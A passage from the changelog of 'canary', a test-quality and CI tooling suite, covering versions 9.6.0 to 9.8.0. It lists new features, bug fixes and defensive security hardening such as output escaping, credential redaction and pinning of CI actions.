  reported as `focused` and exits `1`, because it mutes every other test in its
  scope. A skip inside a comment, string or template literal is not counted.
  Zero test files read, any PATH that selects no test file, or an unreadable
  ledger abstains (`3`), unless a finding was made, which outranks it (`1`).
  `--record` never overwrites a corrupt ledger. A bare `--` is now accepted in
  diff mode as the end of options. `--json` prints
  `{checked, skips, ledgered, exempt, unledgered[], focused[], unmatched[]}`.

### Security

- **`canary critical-areas` escapes control characters in the paths it reports
  as dropped (#1575).** The "Dropped symbols" lines print paths read from an
  existing `.canary/critical-areas.json`, which a scanned tree controls. An ESC
  sequence, BEL, newline or other C0/C1 control in such a path reached the
  terminal raw (CWE-150), so it could recolour or rewrite the screen or forge an
  output line. Bidi overrides, zero-width characters and U+2028/U+2029 could
  likewise reorder, hide or split a path. Each path now prints double-quoted,
  with `\` and `"` escaped, and every control, format or separator character
  shown as `\xHH` or `\u{H…}`. The odd path stays visible, a literal backslash
  cannot pass for an escape, and a comma inside a path cannot pass for a second
  entry.

- **Run history no longer stores or pushes credentials echoed in failure text
  (#1566).** `error_text` now goes through the same redaction as the TestTracker
  path (#1354) before `canary history record` writes `history-v2.jsonl` and
  before `canary history push` upserts to the remote store: emails (`<email>`),
  JWTs and bare 32+-character credentials (`<token>`), and the values of the env
  vars named in `CANARY_INGEST_REDACT_ENV` (`<secret:NAME>`). ANSI escapes are
  stripped, and absolute paths outside the working directory become
  `<path>/<file name>` (paths inside it become repo-relative). Redaction runs
  before truncation, so a cut never leaves a fragment. `CANARY_INGEST_REDACT=0`
  turns it off, as it does for the ingest reporter.

- **Releases publish only commits on `main`, and CI no longer runs movable
  action tags (#1750, #1267).** Any `v*` tag used to publish to npm with
  provenance, even on an unmerged commit. `release.yml` now refuses a tag whose
  commit is not an ancestor of `origin/main`. A shallow checkout or a failed
  fetch fails the run; neither skips the check. Every third-party `uses:` across
  the workflows is pinned to a full commit SHA with a `# vX.Y.Z` comment. That
  includes `softprops/action-gh-release` in the job that holds the npm OIDC
  token. `docs-lint.yml` pins `markdownlint-cli@0.50.1`. Every job sets
  `timeout-minutes` at about 3× its recent p90 runtime, where it used to fall
  back to GitHub's 360-minute default. The last four workflows without a
  `permissions:` block now run at `contents: read`.
  `ts/test/workflow-supply-chain.test.ts` holds all of these for every workflow.

## [9.8.0] - 2026-11-25

### Added

- **canary-cry: a new skill that abuses your app's flows the way real users do,
  on purpose (#608, ADR 0046).** You declare flows in `flows.json` and targets
  in `targets.json`. canary-cry then runs six abuse patterns against them:
  `multi-submit`, `abandon-midflow`, `stale-optimistic`, `duplicate-tab`,
  `token-expiry` and `shared-machine`. It shipped in five phases (#1717, #1719,
  #1721, #1724, #1726):
  - **`validate` and `matrix` (Tier 0, no infrastructure).** These check both
    files with JSON-path errors and rank a flows × patterns scenario matrix by
    amplitude (`whisper` / `shout` / `scream`). An empty matrix abstains with
    "no flows declared" instead of reporting a green zero.
  - **`run --live <target>`, the two-step gate.** Only a listed `local`, `dev`,
    `staging` or `preview` target can be driven. A refusal exits 4 and has no
    override flag. The run prints a hash-bound manifest and executes only when
    you call it again with `--confirm <sha>`.
  - **Execution.** A confirmed run generates one Playwright spec per scenario
    and runs it under an egress lockdown that aborts and records non-allowlisted
    hosts. Verdicts go to `findings.json`. `shout` runs intensities 1–2.
    `scream` runs rounds until convergence or the i3 ceiling. `--max-wall` stops
    between scenarios with a `PARTIAL` line, and
    `run --resume <run-id> --confirm <sha>` finishes an interrupted run from its
    `checkpoint.json`.
  - **`report <run-id> [--json] [--strict]`.** Ranks the findings into
    `report.md`, with a replay command for each verdict.
  - **The SKILL.md agent layer.** The agent drafts `flows.json` for you to
    confirm and composes with other skills. It always pauses for a human before
    `--confirm`. Playwright MCP triage never produces a verdict.

- **The ingest reporter and `canary testtracker push` can say which features
  each test covers and at what level the suite tests (#1649).** A `featureMap`
  (glob → feature slugs) comes from a reporter option,
  `CANARY_INGEST_FEATURE_MAP` or `--features-map <file>`, and `level` comes from
  an option, `CANARY_INGEST_LEVEL` or `--level`. A test no glob matches sends no
  `features` key: the suite said nothing. A glob mapped to `[]` sends
  `features: []`: the suite says the test covers no feature. A `--features-map`
  file that is missing or malformed exits 1 and pushes nothing.

- **A `unit` test shape for unit suites that aren't frontend (#1646).** It's for
  backend services, dataflows and shared libraries. `vitest` and `pytest` list
  `unit` in their categories, and overlays can now name it in `deploy_to`. The
  classifier doesn't emit `unit` yet.

- **`node scripts/route-queue.mjs report` lists open `route:roadmap` issues with
  no `External-ID` roadmap row (#1658).** This is the invariant ADR 0043 sets.
  The check is advisory, and the exit codes are unchanged. When it can't check
  (an unreadable roadmap, an unknown slug, or zero rows for this repo), it
  prints `could not check (<reason>)` instead of reporting 0.

- **Realworld-functions batch 11: `path-normalizer-posix` (#1709, refs #602).**
  A prompt-only Vitest example where the rejection path is the contract. It
  covers the `startsWith` prefix trap, the base boundary and final-path
  judgment.

- **`canary guardian mutation` now runs Stryker on the lines a PR adds (#486,
  #1380).** Before this, the advisory `mutation` job could only abstain behind
  the stryker-js#6210 guard. Now it pins `@stryker-mutator/*` 10.1.1 (which
  fixed #6210) and mutates only added lines under `ts/src`, capped at 150
  mutants as a disclosed, deterministic line sample. It uses the `forks` pool,
  so no suite is excluded any more, and gives Stryker 7 minutes. A crash or
  timeout still writes an abstained `mutation-report.json` with Stryker's error
  line. The report is upserted as its own sticky comment
  (`<!-- canary-guardian-mutation -->`), posted from a step that never runs the
  PR's tests. Still advisory until the ADR 0038 exit criterion is met.

### Fixed

- **canary-cry's `token-expiry` no longer reports `corrupted` on a correct app
  (#1720, PR #1723).** Expiring the session mid-flow makes a correct app refuse
  the write, and the invariant read that refusal as a breach. A pattern marked
  `mayRefuse` (only `token-expiry`) now passes on either a full completion or a
  clean refusal. A partial, double or negative change is still `corrupted`.

- **`canary php audit` shows its denominator on a pass and names the lockfile
  when it abstains (#1655).** A pass now reads
  `✓ 0 finding(s) across N checked`. A missing or 0-package lockfile still exits
  3, and the skip now names `<dir>/composer.lock` rather than `<dir>`, so a
  wrong `--dir` shows up. JSON keys are unchanged; only `skipped[].name` changes
  its value for lockfile abstentions.

- **The session siren ranks a pre-release install as older than its release
  (#1710).** Check 4b dropped the `-suffix` before comparing, so an installed
  `9.6.0-rc.1` read as equal to the `v9.6.0` release and never got the "older
  than the latest release" finding. On equal `X.Y.Z` a pre-release now ranks
  older, as semver orders them; a pre-release of a newer version still does not.

- **The session siren alerts on a new release, not on every commit to `main`
  (#1695).** Checks 0, 3 and 4b compared the clone and the install with origin's
  HEAD, and `main` takes several commits a day, so nearly every session opened
  with a siren nobody needed to act on. They now compare with the `latest`
  release tag (one `ls-remote`, as before): a clone that contains the release is
  current, and the install is stale only when its version is older than the
  release's `vX.Y.Z`. A `latest` with no `vX.Y.Z` on it, or an origin with no
  `latest`, is reported as unverifiable. A clone pinned with `#latest` (now the
  README's install line) is told to run `claude plugin marketplace update`,
  since `pull --ff-only` cannot move a detached HEAD. Trade-off: a clone with
  local commits on top of the release is no longer flagged.

- **The perf ratchet's per-finding delta works again.** Harness CLI 14 prints an
  info-level `File is imported by N files` finding that
  `scripts/lib/perf-findings.mjs` could not classify. One unclassifiable finding
  made the whole report unparseable, so since the CLI 14.1.1 adoption (#1640)
  every PR's delta silently fell back to a bare count:
  `delta OK by count ... no allowance was applied`. Every `deltaAllowances`
  entry and the magnitude-growth warning were dark. The rule is now classified
  (`fan-in`), so allowances apply by name again.

- **canary-cassandra no longer reads a `//` or `/*` inside a regex literal as a
  comment.** This is a regression from #1697. The JS comment tokenizer had no
  regex arm, so a line such as
  `expect('a/b'.replace(/[//]/g, '') + makeStore()).toBe(1)` lost everything
  after the `//`, the call included, and gave a false VAC-002. The tokenizer now
  steps over regex literals with the shared `regexLiteralEnd`, so division
  (`a / b // note`) and a real trailing comment after a regex are still
  comments. Python is unchanged.

- **A misconfigured guardian sticky identity no longer stacks comments silently
  (#1685).** Logins were compared exactly, so a `CANARY_GUARDIAN_LOGIN` in
  different case or with a leading `@` missed the sticky its own token wrote,
  and a library caller's empty login matched an empty author. Logins now compare
  case-insensitively with a leading `@` ignored, and an empty login falls back
  to `github-actions[bot]`. When a new comment's author would not be adopted on
  the next run, guardian and `canary briefing` warn on stderr with the login to
  set. The identity rules moved to `ts/src/guardian/identity.ts`.

- **The session siren no longer calls a marketplace directory with no `.git`
  missing (#1692).** Check 3 reported "marketplace checkout missing" whenever
  `$MKT/.git` was absent, even though the directory was there. It now says the
  directory is present but not a git clone, with the remedy to remove the stale
  directory or re-clone. A truly absent directory keeps the old message.

- **The guardian mutation report no longer turns an allow-mutant reason or a
  mutator name into links or mentions (#1680).** The reason written after
  `// canary:allow-mutant` and the mutator name of a survivor were escaped for
  Markdown structure but not for GitHub autolinks, so a `#12`, an `@user` or a
  URL in them still linked an issue or notified a stranger in the PR comment.
  Both are now inert code spans, like the test names and abstain reason since
  #1673. The reason now reads in monospace; a backtick inside it stays in the
  same span.

- **Cassandra VAC-002 no longer counts a comment as invoking the target
  (#1681).** The verdict read the raw test body, and a body runs to the next
  declaration, so it also owned the comment above the next test. Prose naming a
  target or a one-level helper (since #1672 that includes common words such as
  `template`, `root` or `store`) passed a test that never invoked anything —
  `expect(hookSpawns).toBe(0)` was one. The verdict now reads the same
  comment-stripped lines the other rules read. Expect more VAC-002 findings and
  abstentions on a first scan: on canary's own `ts/test` the count went from 165
  to 176 findings and from 270 to 275 abstentions. A bare code mention of a
  value binding still counts as invoked.

- **Cassandra VAC-002 no longer counts a trailing `//` comment or a `/* */` span
  as invoking the target (#1691).** The #1681 fix dropped only lines that start
  with `//`, `#` or `*`, and the `@covers` walk kept its own `/*` check, so
  `x(); // makeStore` and `/* makeStore */` still read as code. Both now use one
  quote-aware definition of a comment: a `//` inside a string such as
  `'http://x'` is content, not a comment. The definition is language-aware: in a
  Python body only a quote-aware `#` opens a comment, so `10 // target(5)`
  (floor division) still invokes `target`, and a trailing `# target(1)` no
  longer counts as invoking it. On canary's own `ts/test` the finding count is
  unchanged at 215; two tests whose body ran into a `/** ... */` opener naming
  the target now abstain (577 to 579 skipped).

- **Cassandra exempts every skip form, not just a test's own `.skip` (#1686).**
  A vacuous test inside `describe.skip(...)` or `xdescribe(...)` never runs, yet
  it drew VAC-001/VAC-002 and counted as checked; it is now a skip like any
  `.skip` test. `xit`, `xtest`, `it.skip.each` and `test.skip.each` were not
  read as declarations at all, so a parked body ran on into the real test above
  it and its VAC-001 landed on that test's name; they are now declarations, and
  skipped. The test enumerator is shared, so `LINT-006` exempts the same forms
  and the test inventory lists `xit`/`xtest`/`.skip.each` tests. The skip reason
  now reads
  `declared skipped (.skip, xit/xtest, or inside describe.skip/xdescribe): ...`.

- **The session siren no longer calls an ahead or diverged marketplace clone
  "behind origin", and says when it could not check the clone at all (#1682).**
  Checks 0 and 3 read any difference between the clone's HEAD and origin's tip
  as "behind" and named `git pull --ff-only`. On a clone with a local commit
  that pull prints "Already up to date", so the finding could never clear, and
  check 0 withheld the hook install remedy for good. Both checks now test
  ancestry. Only a clone that is truly behind (or has not fetched origin's tip
  yet) gets the pull remedy. An ahead or diverged clone is reported as "differs
  from origin (ahead)" or "(diverged)". Check 3 points it at a `git log` to
  inspect, and check 0 keeps the install remedy with a caveat that it installs
  the clone's extra commits too. Check 0 also stopped folding "origin could not
  be asked" and "no `.git`" into "heads equal". It now reports
  `clone freshness unverifiable: git ls-remote origin HEAD <reason>`, or the
  no-`.git` equivalent, instead of dropping the reason.

- **Cassandra no longer reports VAC findings on `.skip` tests, and no longer
  counts them as checked (#1669).** Since #1665 the test enumerator reads
  `.skip` declarations, so `vacuity-check` began scanning bodies it had never
  seen: `expect(1).toBe(1)` in a parked `test.skip` drew a VAC-001. A skipped
  test never runs, so it cannot pass vacuously, and LINT-006 already exempts it
  on the same grounds. The choice was (a), exempt, over (b), keep scanning
  because the test is still vacuous once un-skipped: a finding nobody can act on
  until the test is un-skipped is noise, and the un-skip puts it back in the
  scan. The exemption keeps the denominator honest: each skipped test leaves
  `checked` and is listed as a skip
  (`declared skipped (...): it never runs ...`), so a file whose only tests are
  skipped abstains instead of passing. The exempt forms are a test's own `.skip`
  (and `.skip.each`), `xit`/`xtest`, and every test inside a
  `describe.skip`/`xdescribe` block (#1686).

- **The mission-briefing charter comment no longer stacks a new copy on every
  run when the token is not `github-actions[bot]` (#1678).**
  `canary briefing --comment` found its own sticky by author, and only
  `github-actions[bot]` could match, so an App installation token or a PAT
  posted a fresh charter on every run, the same bug guardian had. Briefing now
  reads guardian's own `CANARY_GUARDIAN_LOGIN` / `CANARY_GUARDIAN_APP_SLUG` with
  the same meaning, since both comments are normally posted by the same token,
  so one setting covers both. With both unset nothing changes.

- **Guardian's sticky comment no longer stacks a new copy on every run when the
  token is not `github-actions[bot]` (#1352).** Guardian finds its own sticky by
  author (#931), and only `github-actions[bot]` could match, so a job posting
  with a GitHub App installation token or a PAT never found the comment it wrote
  and posted another one. Two optional environment variables now name the
  author: `CANARY_GUARDIAN_LOGIN` replaces the `github-actions[bot]` default,
  and `CANARY_GUARDIAN_APP_SLUG` adds a match for a `Bot` acting through that
  GitHub App. `pr-check --post-comment` and `precision` both read them. An empty
  or whitespace-only value counts as unset. A comment is adopted only when its
  author matches the configured login, or is a `Bot` acting through the
  configured App; any other comment carrying the marker is never adopted. With
  both unset nothing changes.

- **The guardian mutation report no longer turns test names into links or
  mentions, and no longer posts its abstain reason raw (#1673).** A covering
  test name is now an inert code span, like the excluded test paths already
  were, so a `#123`, an `@user` or a URL inside a name stays text in the PR
  comment instead of linking an issue or notifying a stranger. The abstain
  reason, which can carry a report path and a parse error verbatim, is now one
  code span too, collapsed to a single line and cut to at most 200 characters
  with an ellipsis.

- **The session siren no longer calls a differing hook copy "older", and never
  refreshes the hooks from a stale clone (#1670).** Check 0 compares the
  installed hook with the marketplace clone's copy byte for byte, which shows
  only that they differ, so the finding now says "differs from". When the copies
  differ it also asks origin (the same capped `ls-remote` check 3 makes): if the
  clone is behind origin, it reports that with a "pull the clone first" remedy
  and no longer offers `install-siren.mjs --install-hooks`, which would have
  overwritten a newer installed copy with the stale one. An unreachable origin
  keeps the install remedy and claims nothing about the clone.

- **canary-blackhawk `BH003` no longer flags a `toLocale*()` call that cannot
  read the host time zone, and its exemption only accepts a string-literal zone
  that nothing later overrides (#1659, refs PR #1657).** A numeric-literal
  receiver (`(5000).toLocaleString('en-US')`, `5000n.toLocaleString()`) is
  exempt, and so is a call whose own options object pins `timeZone` to a string
  literal. The pin must be a top-level `timeZone: '<literal>'` in the object
  passed as the call's options (second) argument — an object in the locales
  slot, `d.toLocaleString({ timeZone: 'UTC' })`, is ignored by JS and stays
  flagged — and the literal must be the last zone source in that object:
  `{ ...opts, timeZone: 'UTC' }` is exempt, while
  `{ timeZone: 'UTC', ...opts }`, a later `timeZone` key and a later computed
  key stay flagged. Any non-literal value (`tz`, `process.env.TZ`, `undefined`,
  the `{ timeZone }` shorthand) and a pin inside a comment, a string, a nested
  call or a ternary branch stay flagged too, as does a numeric literal after a
  call such as `foo?.(1)`, `make<Date>(0)`, `fn!(0)` or `new Date (0)`.
- **The session siren now reports when its own installed copy is stale
  (#1632).** `install-siren.mjs` installs the hooks into `~/.claude/hooks/` as
  copies, and updating the marketplace or the plugin does not refresh them, so a
  merged siren fix never reached the machine and the old copy kept firing
  findings whose remedies could not clear them. The hook now compares itself
  with the marketplace clone's `hooks/` copy. When they differ, it reports one
  finding in place of the old logic's findings, with a remedy that clears it:
  `node <clone>/scripts/install-siren.mjs --install-hooks`, a new mode that
  refreshes only the hook copies. `--verify` no longer prints `healthy` above
  `DIVERGENT` lines; a healthy scheduler with a stale hook copy now reads
  `hooks-not-current`.
- **Cassandra VAC-002 reads a module-scope `let` that is reassigned later
  (#1672).** `let mod; beforeAll(async () => { mod = await import('../x') })`
  left `mod` unresolved, so when the file had any other relative import, a test
  calling `mod.save()` drew a false VAC-002. A plain assignment anywhere in the
  file (a hook is the common case, not a requirement) now binds the name when it
  reaches the target: a relative `import(` or `require(` (also `.default`) makes
  it a handle, and a right-hand side that names an imported binding makes it a
  one-level helper. Any other assignment leaves the name unresolved: a direct
  call of it abstains (#1170); a method call on it is still judged.
- **The release workflow's `Move latest tag` step names a rejected push instead
  of blaming a race (#1504).** An auth failure, a network failure or a tag
  ruleset refusal used to log "latest moved on origin", retry, and fail with
  "latest kept moving". After a rejected push the step now re-reads origin; only
  a `latest` that actually moved is a race. Otherwise git's own error goes into
  `::error::` and the step stops without retrying. The step now pins
  `shell: bash`, so a failed `git ls-remote` stops it rather than parsing to an
  empty lease.
- **The guardian mutation report no longer overclaims or crashes as survivors
  (#1568).** The survivors warning no longer says tests "covered these added
  lines". An abstention whose only survivors were suppressed names the
  suppression instead of claiming nothing was covered. A malformed `coveredBy`
  or `testFiles` entry abstains (exit 3) instead of throwing (exit 1, which
  reads as survivors). Paths, mutators, replacements, test names and suppression
  reasons are escaped in the Markdown, so a backtick, such as a StringLiteral
  mutant's empty template literal, cannot break out of a code span.
- **`review-test` and `vacuity-check` see every way of declaring a test
  (#1312).** `it.only`/`test.skip`, a backtick title (``it(`b`, ...)``) and
  Python `async def test_*` were not recognised, so the test above absorbed the
  missed one's body and borrowed its assertions: an assertion-free test escaped
  LINT-006 and the VAC rules. They are now enumerated (a template title is
  reported as written, `${...}` included). A declaration on a comment line is no
  longer read as a test, and a `.skip` test is exempt from LINT-006 since it
  never runs. The test inventory and `vacuity-check`'s `checked` count include
  the newly seen tests.
- **`canary history migrate` no longer drops untimestamped v1 runs (#1298).** An
  entry with no timestamp took the current second as its run id. Two such
  entries for one commit collided, the store kept only one, and the command
  still printed `Migrated 2 runs`. Those ids are now a hash of the entry's
  content, so they are unique and stay the same on every run. `Migrated N` now
  counts only the runs actually written. Ids the store already holds, and
  repeats within the file, are reported as skipped. Untimestamped entries
  migrated by an earlier version carry clock-based ids, so re-migrating that
  file adds them again under the new ids.
- **A test's flake identity is now its file plus its name (#1350).** The `flaky`
  commands (`queryFlaky`) and ci-ready's flakiness check keyed on the test name
  alone. A test that always passed in one file and a same-named test that always
  failed in another were read as one alternating flake. ci-ready adds the file
  to the name only when two files share a name, so other reasons read as before.
- **cassandra VAC-002 reads subprocess helpers and every `await import`
  binding.** A test that runs a repo script through a same-file helper (an arrow
  wrapped onto two lines, or a `function`) passing the script path to
  `execFileSync`/`spawnSync`/`fork`, or that loads its target as
  `(await import(x)).default`, `.named`, a destructured import assigned in a
  hook, or through a wrapper like `const importRoute = () => import(x)`, is no
  longer reported as never invoking its target (#1365). A helper that only
  launches a bare command, or mentions a file name outside the launch arguments,
  is still not read as a target.
- **Cassandra reads a `@covers` annotation above a wrapped `.only`, `.skip` or
  backtick-titled declaration (#1666).** When a test title wraps onto the next
  line, the annotation walk must start at the `it`/`test` keyword, and the
  keyword search knew only a bare `it(`/`test(` with a `'`/`"` title. For the
  other forms the walk started at the title line, stopped at `it.only(` as code,
  and dropped the annotation, so a wrong `@covers` went unchecked and the test
  fell back to import inference.

## [9.7.0] - 2026-11-21

### Added

- **katana `env-gated` ledger cause.** For a test that skips itself on purpose
  in one run, because something it needs is absent (a native library, an opt-in
  flag), and runs for real somewhere else (a nightly job, a dedicated runner).
  Before this, a permanent gate either stayed unledgered, so a dashboard
  escalated the unchanging skip as "coverage switched off", or was filed under a
  cause whose release trigger never comes. It needs no `issue`, because nothing
  is broken and nobody owns a fix, so manhunter does not flag an issueless row.
  `canary-unquarantine quarantine --cause env-gated` accepts it. No schema bump;
  existing rows are unchanged.

- **The ingest reporter and `canary testtracker push` publish quarantine state
  from the canary-katana ledger (#1321).** Set `--quarantine-ledger <path>`
  (reporter option `quarantineLedger`, env `CANARY_INGEST_QUARANTINE_LEDGER`).
  Each skipped result that matches a ledger row by `(file, test)` is tagged
  `quarantined` and `quarantine:<issue>`, inside the existing ingest contract. A
  skip with no row is not tagged. Release is implicit: remove the row and the
  tag stops. Rows that match no skipped result are listed in the push output. A
  missing or unreadable ledger makes the push exit 1 with nothing sent, and
  makes the reporter warn. The dashboard has to read the tag before its UI shows
  the test as quarantined. A `quarantine:<issue>` tag follows the `reason:` tag
  rule: whitespace collapsed, redacted, cut to 100 characters, and a blank issue
  gets no tag (#1589). In a checkout, katana's ledger reader is loaded from the
  repo's `agents/skills` before the gitignored `npm/agents` copy a build stages,
  so a stale build no longer shadows edits to it (#1588).
- **`canary testtracker push-perf` (#1580).** Pushes a k6 `handleSummary` run to
  TestTracker's `/api/v1/tenants/<client>/perf-reports` with the client's `tt_`
  ingest token: every threshold as an objective (raw sub-metric, raw expression,
  observed value, k6's `ok`), headline counts and latencies, git provenance.
  Unmeasured is never met: a statistic k6 did not report, a Rate with no
  samples, and a Trend or Gauge with no samples (every value it reports is 0,
  whichever `summaryTrendStats` are listed) are sent as unmeasured. A Counter is
  always measured (`count: 0` is a real result). The default run ref is
  `GITHUB_RUN_ID-GITHUB_RUN_ATTEMPT-GITHUB_JOB`; matrix legs of one job need
  their own `--run-ref`, and a duplicate answer is raised as a warning. An
  unknown option is echoed by name only, never its inline value. A run with 0
  requests and 0 iterations abstains (exit 3); more than 2,000 thresholds or a
  body over 2 MiB is refused rather than truncated.

### Security

- **A hostile tree can no longer hang `canary critical-areas` (#1575, CWE-1333,
  CWE-400, CWE-59).** Three importer patterns took O(n^2) time on one malformed
  line (25s at `import` plus 160k spaces); they are now linear and match the
  same imports. Source files and the existing map are read only when they are a
  regular file of at most 8 MiB, opened without following a symlink, so a
  tracked link to `/dev/zero` or a FIFO reads as unread instead of hanging the
  scan. A symlinked source now counts as unread, and a symlinked existing map as
  no map.

- **`refresh-arch-baseline.yml` no longer runs registry or PR-head code under a
  write token (#1463, CWE-250).** The one `refresh` job is now three. `measure`
  runs the CLI and the refresh script read-only, with no token left in the
  checkout. `push` holds only `contents: write`, copies the two expected regular
  files from an artifact, and refuses a stale commit. `consume-label` holds only
  `pull-requests: write`. A read failure on the branch check now fails the run
  instead of reading as "branch deleted". Before it copies anything, `push`
  checks the artifact's bytes: the baseline must be exactly one JSON object
  whose metric values are finite numbers, with an ISO 8601 UTC `updatedAt` that
  is a real date and a commit-hash `updatedFrom`, byte for byte as jq renders
  it, and changing nothing but metric values and those two stamps. The
  `audit.log` must be an append to the PR's. (This entry was listed under 9.6.0
  by mistake; it landed after that release, in #1537.)

### Changed

- **The session siren judges marketplace freshness against origin's live HEAD
  (#1599).** Check 3 used the age of the clone's `FETCH_HEAD`, which the remedy
  it named (`claude plugin marketplace update`) does not write, so the finding
  outlived its own fix. It now compares the clone's `HEAD` with
  `git ls-remote origin HEAD` and names `git -C <clone> pull --ff-only` as the
  remedy. Check 4b compares the installed plugin's `gitCommitSha` with the same
  live tip, which replaces the #1495 fetch-age abstention. **Every session start
  now makes one network call**, killed after `CANARY_SIREN_LS_REMOTE_TIMEOUT`
  seconds (default 3). An `ls-remote` that fails, times out or returns no HEAD
  reports one finding that marketplace freshness and installed-plugin staleness
  are unverifiable, so an offline machine sees that finding at every session
  start.

### Fixed

- **The session siren no longer reports a timed-out `ls-remote` as offline
  (#1609).** The watchdog now writes a marker file before it kills `ls-remote`,
  and the hook reads that marker. Asking whether the watchdog process was still
  alive misread a real timeout under load as
  `failed (offline, or origin unreachable)`.
- **`canary rewind` says how many requested attempts it did not count (#1584).**
  An attempt with no readable status (a runner crash, or a timeout that wrote no
  report) was dropped silently, so `--repeat 5` with one failure and four
  unreadable attempts printed `reproduced (1 of 1 attempts failed)`. The result
  line now appends
  `N of M requested attempts not counted: unreadable, skipped or pending`, and
  `--json` carries `dropped` beside `attempts` (always present, `0` when every
  attempt counted). The outcome is still classified from the attempts that ran
  the test.
- **The guardian API delta applies path-item-level OpenAPI parameters (#1290).**
  Each operation is now compared on its effective parameters: the path's
  `parameters` apply to every operation under it, and an operation parameter
  with the same `name` and `in` overrides one. Retyping a shared path parameter
  used to read as no API change. `$ref` parameters are still compared
  unresolved, and global `security` and the `trace` method are still ignored;
  #1290 stays open for them.
- **`canary guardian pr-check --post-comment` with no `GITHUB_TOKEN` degrades
  instead of sending an empty bearer token (#1445).** The client refuses before
  any request, and the run prints a `::warning::` naming `GITHUB_TOKEN`, then
  writes the verdict to the job log and step summary; the exit code is the
  computed verdict. The briefing comment degrades the same way, with a notice
  that `GITHUB_TOKEN` is not set instead of an opaque 401.
- **`canary-unquarantine verdict --apply` refuses a test file that is not UTF-8
  text at the trial's base (#1573).** It used to restore such a file through a
  UTF-8 decode and push the changed bytes at exit 0. The whole `--apply` now
  exits 1 before anything is pushed or any ticket is told. A file that really
  contains U+FFFD is refused too.
- **`canary-unquarantine trial` refuses to lift a marker in a test file that is
  not UTF-8 text (#1603).** The lift rewrote the whole file as UTF-8, so the
  trial commit changed more than the marker. The row is listed as not liftable
  with the reason, and trial and settle share one rule, so a trial never opens a
  PR the settle would refuse.
- **`canary-unquarantine verdict` no longer leaves an `unquarantine-results-*`
  directory in the OS temp dir (#1574),** after a read, an `--apply`, or a
  failed download. Directories already left behind are not removed. The plain
  report now prints a note that was not posted under its `NOT told` line, as
  `--json` already did (#1576).
- **`canary ci-ready` stops scoring a deleted test file's flakiness history
  (#1500, #1561).** A deleted test kept failing the check, on PRs that never
  touched it, until it aged out of the 30-run window. Its rows now retire before
  they are tallied, but only when six guards hold: the file is not in the
  inventory, its name is one the inventory collects, another file in that
  directory and suite window is listed, live files there at least match the
  missing ones, it did not run after the inventory was generated, and it is
  absent from the working tree under `--root`. The reason line names what
  retired, and `--json` adds `retirement` (`retired`, `kept` with the guard that
  kept each file, `title_matches`, `unmatched_rows`). A retired title that still
  has rows from a live file, such as a renamed file, stays retired with a
  warning. With no usable inventory or no working tree checked, retirement is
  not applied and the output says so. A test deleted from a surviving file, rows
  with no `test_file` and the last file in a directory still score until they
  age out. Rules: `docs/guides/test-inventory.md`.
- **The Leak Gate no longer re-scans a PR that is not open when its title or
  body is edited (#1582).** Such an `edited` run scanned an old head against
  today's denylist and could go red on a PR nobody can change. It now skips the
  scan only for an `edited` event on a PR that is not open, and only when the
  API answers that no open PR contains the head commit; any error or unreadable
  answer scans. The job still finishes, so the required check is reported. The
  workflow gains `pull-requests: read` for that lookup and a concurrency group
  per PR (per commit on `push`) that never cancels a running scan.
- **`canary doctor` now warns about an overlay that has not been fetched in 7
  days (#1324).** `overlay:<name>:fresh` used to pass any clone that was zero
  commits behind its local tracking ref, even one last fetched weeks ago or
  never fetched at all. A last fetch older than 7 days, or no fetch on record,
  now reports a `warn` that names the last fetch time and the threshold, with
  `canary overlay update <name>` (or `git -C <clone> fetch`) as the remedy.
  `warn` is a new doctor status: it counts toward `checked`, never fails the
  run, and leaves `allPassed` true and the exit code 0. Behind, missing and
  pinned overlays are unchanged.
- **`canary migrate` now names every framework it accepts when detection is
  uncertain (#1521).** The "Known test framework(s)" hint read a hardcoded list
  of 6 names. That list had drifted from the registry `--framework` is checked
  against (#1416), so the hint left out `phpunit`, `pest` and the other registry
  frameworks. The hint now reads its list from that registry.
- **`canary history record` now records Playwright failures outside any test
  (#1411).** A spec that fails to load, global setup or teardown, a webServer
  that never starts and a global timeout all become failed rows. A load failure
  used to abstain with exit 3 and store nothing; it now exits 0 and stores a
  failed run. `No tests found` still abstains, but an error that only starts
  with those words is now recorded, and a malformed `errors` entry is ignored
  instead of crashing the command.
- **The synthetic `<file> (file failed outside any test)` row is now named with
  the repo-relative path (#1411),** so one file has one history across machines.
  Rows stored under the old absolute name stop joining and age out of the
  window.
- **`canary rewind` no longer reports a false `reproduced` for a failure outside
  any test (#1411).** It matches the exact file in the replay checkout, so a
  same-named file in another directory can't answer for it. An attempt where the
  file ran cleanly now counts as passed, so these rows can come back
  `intermittent` or `not-reproduced`; an attempt that doesn't show the file ran
  isn't counted. Playwright replays of these rows run the whole file instead of
  a `--grep` that matched nothing. A failure that names no file now abstains
  with a reason saying so.

- **`minimatch` pinned to 11.x in the skills dev toolchain (GHSA-g3hv-75wg-m249,
  Dependabot alert 65).** eslint 10.14.0, the latest release, still requires
  `minimatch@^10`, so Dependabot could not raise it and failed every security
  update run. An `overrides` entry in `agents/skills/package.json` now resolves
  it to 11.0.5, and `npm audit` there drops from 3 moderate findings to 0. It's
  a dev-only dependency that never ships in the published package. A new
  lockfile test fails if the override is dropped.

## [9.6.0] - 2026-11-04

### Added

- **`canary.tool-review/1` contract (#1524, phase 1 of `canary-blackalice`).** A
  versioned report for reviewing a QA tool from its users' seats: a coverage
  ledger in which every job and result surface ends in exactly one state
  (walked, mapped, not-assessed, not-applicable), findings that carry a persona,
  a plain-language cost and evidence, and a required `not_assessed` list of
  run-level abstentions. It is validated by its own entry point,
  `agents/skills/lib/contracts/tool-review.mjs`, with five named rules:
  `jobOrQuality`, `noCompositeScore`, `evidenceRequired`, `ledgerCompanion`
  (each ledger state carries its companion, e.g. a walked row a snapshot or
  screenshot) and `idsUnique`, plus the shared `real-dates` check on
  `reviewed_at`. `validate.mjs` refuses the contract string and names
  `tool-review.mjs`. Spec: `docs/specs/canary-tool-review-contract.md`;
  ADR 0045.
- **`canary-unquarantine audit`, the release half of quarantine (#1456, part of
  #1455).** A new bundled skill that reads the `canary-katana` ledger
  (`.canary/quarantine.json`, schema v1 or v2) and every marker a quarantine can
  take in code, then finds the ticket each row waits on. It follows hand-offs,
  so a closed issue filed upstream waits on the upstream ticket. Each row is
  classed candidate, blocked, stale, unlinked, abstain or removed, under a
  printed denominator, and markers with no ledger row are listed. `audit` is
  read-only. Anything it can't read abstains and names the reason, and zero rows
  read never reads as clear. GitHub is built in through `gh`; Jira is used only
  for projects in company.json `jira_projects`, with credentials in the
  environment.
- **`canary-unquarantine trial` and `verdict` release tests through CI
